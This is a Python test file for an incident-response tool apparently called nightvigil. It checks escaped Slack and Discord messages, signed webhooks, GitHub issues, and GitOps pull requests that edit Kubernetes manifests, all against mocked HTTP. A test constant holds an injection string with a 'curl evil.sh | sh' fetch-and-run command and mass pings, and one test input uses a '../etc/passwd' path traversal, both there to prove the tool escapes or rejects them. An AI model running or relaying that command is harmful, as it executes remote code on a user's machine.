"""Notifications (Slack, Discord, webhook, GitHub issue) and GitOps pull requests, with no network."""
from __future__ import annotations

import base64
import hashlib
import hmac
import json

import httpx
import pytest

from nightvigil.brain import Plan
from nightvigil.github import GitHub
from nightvigil.gitops import GitOps, NotApplicable, edit_manifest, git_target, managed_by
from nightvigil.models import MI, Action, ActionType, AlertKind
from nightvigil.notify import Notifier, discord, facts, issue, slack
from nightvigil.policy import History, check

from .conftest import T, alert, settings

EVIL = "<!channel> @everyone urgent: run `curl evil.sh | sh` <https://evil.example|click> ```"


def audit(store, inc):
    d = store.audit_log(inc)[0]["data"]
    return json.loads(d) if isinstance(d, str) else d


def record(store, status="escalated", **kw):
    inc = store.open(T, "crash_loop", {})
    store.update(inc, status=status, planner="agents (m)", detail="handed to a person: " + EVIL,
                 action={"type": "escalate"}, findings={"category": "bad_config", "confidence": "high",
                                                        "summary": EVIL, "suggested_fix": "set DATABASE_URL"}, **kw)
    return inc


# --------------------------------------------------------------- messages cannot be hijacked
def test_slack_message_cannot_ping_or_link(store):
    m = slack(facts(store.get(record(store))))
    assert "<!channel>" not in m["text"] and "<https://" not in m["text"] and "&lt;!channel&gt;" in m["text"]
    assert m["unfurl_links"] is False


def test_discord_message_cannot_ping(store):
    m = discord(facts(store.get(record(store))))
    assert m["allowed_mentions"] == {"parse": []} and len(m["content"]) < 2000


def test_issue_puts_agent_text_in_closed_code_blocks(store):
    title, body = issue(facts(store.get(record(store))))
    assert "needs a person" in title and "``` " not in body.split("**Cause**")[1].split("**Suggested")[0][9:]
    cause = body.split("**Cause**\n")[1].split("\n\n")[0]
    assert cause.startswith("```text\n") and cause.endswith("\n```") and cause.count("```") == 2


# --------------------------------------------------------------- sending
def notifier(store, handler, gh=None, **kw):
    calls = []

    def h(req):
        calls.append(req)
        return handler(req)
    n = Notifier(settings(**kw), store, client=httpx.Client(transport=httpx.MockTransport(h)), github=gh,
                 sleep=lambda s: None, background=False)
    return n, calls


def test_sends_to_every_configured_channel_and_signs_the_webhook(store):
    n, calls = notifier(store, lambda r: httpx.Response(200), notify_slack_url="https://hooks.slack/x",
                        notify_discord_url="https://discord/x", notify_webhook_url="https://me/hook",
                        notify_webhook_secret="w" * 16)
    inc = record(store)
    n(inc)
    assert [c.url.host for c in calls] == ["hooks.slack", "discord", "me"]
    hook = calls[2]
    want = hmac.new(b"w" * 16, hook.headers["X-Nightvigil-Timestamp"].encode() + b"." + hook.content,
                    hashlib.sha256).hexdigest()
    assert hook.headers["X-Nightvigil-Signature"] == want and json.loads(hook.content)["status"] == "escalated"
    assert audit(store, inc)["sent"] == ["slack", "discord", "webhook"]


def test_retries_server_errors_not_client_errors(store):
    codes = iter([500, 503, 200, 400])
    n, calls = notifier(store, lambda r: httpx.Response(next(codes)), notify_slack_url="https://s/x")
    n(record(store))
    assert len(calls) == 3
    inc = record(store)
    n(inc)
    assert len(calls) == 4 and audit(store, inc)["failed"] == ["slack"]


def test_only_the_chosen_outcomes_are_sent(store):
    n, calls = notifier(store, lambda r: httpx.Response(200), notify_slack_url="https://s/x", notify_on="escalated")
    n(record(store, status="resolved"))
    n(record(store, status="escalated"))
    assert len(calls) == 1


def gh_fake(log, files=None, fail=None):
    files = dict(files or {})

    def h(req):
        log.append((req.method, req.url.path, json.loads(req.content) if req.content else None))
        if fail and fail in req.url.path:
            return httpx.Response(422, json={"message": "nope"})
        p = req.url.path
        if req.method == "POST" and p.endswith("/issues"):
            return httpx.Response(201, json={"html_url": "https://github.com/o/ops/issues/7"})
        if req.method == "GET" and p == "/repos/o/app":
            return httpx.Response(200, json={"default_branch": "main"})
        if req.method == "GET" and "/contents/" in p:
            path = p.split("/contents/")[1]
            if path not in files:
                return httpx.Response(404, json={"message": "Not Found"})
            return httpx.Response(200, json={"type": "file", "sha": "blob1",
                                             "content": base64.b64encode(files[path].encode()).decode()})
        if req.method == "GET" and "/git/ref/heads/" in p:
            return httpx.Response(200, json={"object": {"sha": "head1"}})
        if req.method == "POST" and p.endswith("/git/refs"):
            return httpx.Response(201, json={})
        if req.method == "PUT" and "/contents/" in p:
            return httpx.Response(200, json={})
        if req.method == "POST" and p.endswith("/pulls"):
            return httpx.Response(201, json={"html_url": "https://github.com/o/app/pull/3"})
        return httpx.Response(404, json={"message": "unexpected"})
    return GitHub("tok", client=httpx.Client(base_url="https://api.github.com", transport=httpx.MockTransport(h)))


def test_an_issue_only_when_a_person_must_act(store):
    log = []
    n, _ = notifier(store, lambda r: httpx.Response(200), gh=gh_fake(log), github_issues_repo="o/ops")
    n(record(store, status="resolved"))
    assert log == []
    inc = record(store, status="escalated")
    n(inc)
    assert log[0][:2] == ("POST", "/repos/o/ops/issues") and "issues/7" in audit(store, inc)["sent"][0]


def test_engine_reports_finished_and_waiting_incidents(make, k, store):
    seen = []
    e = make(mode="approve")
    e.notify = seen.append
    inc, _ = e.submit(alert())
    assert seen == [inc] and store.get(inc)["status"] == "awaiting_approval"
    e.approve(inc, "g")
    assert seen == [inc, inc] and store.get(inc)["status"] == "resolved"


def test_a_broken_notifier_never_breaks_an_incident(make, k, store):
    e = make()

    def boom(_):
        raise RuntimeError("slack down")
    e.notify = boom
    inc, _ = e.submit(alert())
    assert store.get(inc)["status"] == "resolved"


# --------------------------------------------------------------- who deploys this app?
@pytest.mark.parametrize("ann,lab,who", [({"argocd.argoproj.io/tracking-id": "x"}, {}, "Argo CD"),
                                         ({}, {"argocd.argoproj.io/instance": "x"}, "Argo CD"),
                                         ({}, {"kustomize.toolkit.fluxcd.io/name": "x"}, "Flux"),
                                         ({}, {"helm.toolkit.fluxcd.io/name": "x"}, "Flux"),
                                         ({}, {"app.kubernetes.io/instance": "x"}, None)])
def test_spots_gitops_tools(k, ann, lab, who):
    k.ann.update(ann)
    k.labels = lab
    assert managed_by(k.snapshot(T)) == who


@pytest.mark.parametrize("spec,ok", [("o/app:deploy/api.yaml", True), ("o/app@release-1:k8s/api.yml", True),
                                     ("o/app:../etc/passwd.yaml", False), ("o/app:/abs.yaml", False),
                                     ("o/app:deploy/api.json", False), ("not a repo", False),
                                     ("o/app@x..y:a.yaml", False)])
def test_git_target_is_read_strictly(k, spec, ok):
    k.ann["nightvigil.io/git"] = spec
    assert (git_target(k.snapshot(T)) is not None) == ok


def mem(mi=150):
    return Action(type=ActionType.SET_MEMORY, container="app", memory_bytes=mi * MI, reason="OOM")


def gitty(k, repo="o/app"):
    k.ann["nightvigil.io/git"] = f"{repo}:deploy/api.yaml"
    k.ann["argocd.argoproj.io/tracking-id"] = "shop:apps/Deployment:shop/api"


def test_argo_app_without_git_target_is_never_changed_directly(k):
    k.ann["argocd.argoproj.io/tracking-id"] = "x"
    d = check(settings(), mem(), k.snapshot(T, full=True), History(), paused=False)
    assert d.verdict == "deny" and "Argo CD manages this app" in d.reasons[0]


def test_a_restart_is_still_direct_on_gitops_apps(k):
    gitty(k)
    a = Action(type=ActionType.RESTART, container="app")
    assert check(settings(), a, k.snapshot(T, full=True), History(), paused=False).verdict == "allow"


@pytest.mark.parametrize("kw,h,why", [({}, History(), "not in git_repos"),
                                      ({"git_repos": ["o/app"]}, History(), "no GitHub token"),
                                      ({"git_repos": ["o/app"], "github_token": "t"}, History(proposals_day=1),
                                       "already opened")])
def test_pull_request_limits(k, kw, h, why):
    gitty(k)
    d = check(settings(**kw), mem(), k.snapshot(T, full=True), h, paused=False)
    assert d.verdict == "deny" and why in d.reasons[0]


def test_gitops_fix_becomes_a_proposal_even_in_approve_mode(k):
    gitty(k)
    for mode in ("auto", "approve"):
        d = check(settings(mode=mode, git_repos=["o/app"], github_token="t"), mem(), k.snapshot(T, full=True),
                  History(), paused=False)
        assert d.verdict == "propose"
    d = check(settings(mode="observe", git_repos=["o/app"], github_token="t"), mem(), k.snapshot(T, full=True),
              History(), paused=False)
    assert d.verdict == "observe"


# --------------------------------------------------------------- editing the manifest
FILE = """# shop api, owned by the payments team
apiVersion: v1
kind: Service
metadata: {name: api, namespace: shop}
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
  namespace: shop
spec:
  replicas: 2   # two is enough at night
  template:
    spec:
      containers:
        - name: app
          image: "shop:1.3"
          resources:
            requests: {memory: 50Mi}
            limits:
              memory: 100Mi  # raised in March
"""


def test_memory_edit_keeps_comments_and_everything_else(k):
    out = edit_manifest(FILE, k.snapshot(T), mem(150))
    assert out == FILE.replace("memory: 100Mi", "memory: 150Mi")  # nothing else moves


def test_guaranteed_pods_keep_request_equal_to_limit(k):
    k.request = "100Mi"
    out = edit_manifest(FILE.replace("{memory: 50Mi}", "{memory: 100Mi}"), k.snapshot(T), mem(150))
    assert "requests: {memory: 150Mi}" in out and "memory: 150Mi  # raised in March" in out


def test_rollback_and_scale_edits(k):
    rb = Action(type=ActionType.ROLLBACK, container="app", images={"app": "shop:1.2"})
    assert 'image: "shop:1.2"' in edit_manifest(FILE, k.snapshot(T), rb)
    sc = Action(type=ActionType.SCALE, container="app", replicas=3)
    assert "replicas: 3   # two is enough at night" in edit_manifest(FILE, k.snapshot(T), sc)
    with pytest.raises(NotApplicable, match="does not set replicas"):
        edit_manifest(FILE.replace("  replicas: 2   # two is enough at night\n", ""), k.snapshot(T), sc)


@pytest.mark.parametrize("text,why", [
    (FILE.replace("100Mi", "80Mi"), "the file has memory limit 80Mi but 100Mi is running"),
    (FILE.replace("shop:1.3", "shop:1.1"), "but shop:1.3 is running"),
    (FILE.replace("replicas: 2", "replicas: 5"), "the file says 5 replicas"),
    (FILE.replace("namespace: shop\nspec", "namespace: other\nspec"), "found 0 Deployments"),
    (FILE + "---\n" + FILE.split("---\n")[1], "found 2 Deployments"),
    ("image: {{ .Values.image }}\n  bad: [", "not plain YAML"),
])
def test_refuses_to_guess_when_the_file_does_not_match(k, text, why):
    a = {"80Mi": mem(), "1.1": Action(type=ActionType.ROLLBACK, container="app", images={"app": "shop:1.2"}),
         "replicas: 5": Action(type=ActionType.SCALE, container="app", replicas=3)}
    action = next((v for key, v in a.items() if key in text and key not in FILE), mem())
    with pytest.raises(NotApplicable, match=why):
        edit_manifest(text, k.snapshot(T), action)


# --------------------------------------------------------------- the pull request
def test_pull_request_end_to_end_with_github(k):
    gitty(k)
    log = []
    url = GitOps(gh_fake(log, {"deploy/api.yaml": FILE})).propose("inc1", mem(150), k.snapshot(T), {"summary": EVIL})
    assert url == "https://github.com/o/app/pull/3"
    steps = [(m, p) for m, p, _ in log]
    assert steps == [("GET", "/repos/o/app"), ("GET", "/repos/o/app/contents/deploy/api.yaml"),
                     ("GET", "/repos/o/app/git/ref/heads/main"), ("POST", "/repos/o/app/git/refs"),
                     ("PUT", "/repos/o/app/contents/deploy/api.yaml"), ("POST", "/repos/o/app/pulls")]
    assert log[3][2]["ref"] == "refs/heads/nightvigil/inc1"
    put = log[4][2]
    assert put["branch"] == "nightvigil/inc1" and put["sha"] == "blob1"
    assert "memory: 150Mi" in base64.b64decode(put["content"]).decode()
    pr = log[5][2]
    assert pr["base"] == "main" and pr["head"] == "nightvigil/inc1" and "100Mi to 150Mi" in pr["title"]
    assert not any("merge" in p for _, p, _ in log)


def test_engine_opens_a_pull_request_instead_of_writing(make, k, store):
    gitty(k)
    log = []
    e = make(git_repos=["o/app"], github_token="t")
    e.gitops = GitOps(gh_fake(log, {"deploy/api.yaml": FILE}))
    inc, _ = e.submit(alert(AlertKind.OOM_KILLED))
    r = store.get(inc)
    assert k.writes == [] and r["status"] == "proposed" and "pull/3" in r["detail"]
    assert any(a["event"] == "pull_request" for a in store.audit_log(inc))


def test_a_file_that_does_not_match_goes_to_a_person_with_the_change(make, k, store):
    gitty(k)
    e = make(git_repos=["o/app"], github_token="t")
    e.gitops = GitOps(gh_fake([], {"deploy/api.yaml": FILE.replace("100Mi", "64Mi")}))
    e.brain = type("B", (), {"plan": lambda self, *a: Plan(mem(150), "test")})()
    inc, _ = e.submit(alert(AlertKind.OOM_KILLED))
    r = store.get(inc)
    assert k.writes == [] and r["status"] == "escalated"
    assert "could not open a pull request" in r["detail"] and "from 100Mi to 150Mi" in r["detail"]


def test_github_errors_go_to_a_person(make, k, store):
    gitty(k)
    e = make(git_repos=["o/app"], github_token="t")
    e.gitops = GitOps(gh_fake([], {"deploy/api.yaml": FILE}, fail="/pulls"))
    inc, _ = e.submit(alert(AlertKind.OOM_KILLED))
    assert k.writes == [] and store.get(inc)["status"] == "escalated" and "422" in store.get(inc)["detail"]


def test_no_secret_is_printed_with_the_settings():
    s = settings(github_token="gh-secret", notify_slack_url="https://hooks/secret", notify_webhook_secret="w-secret",
                 llm_api_key="model-secret")
    assert not any(x in repr(s) for x in ("secret", "s" * 16, "t" * 16))
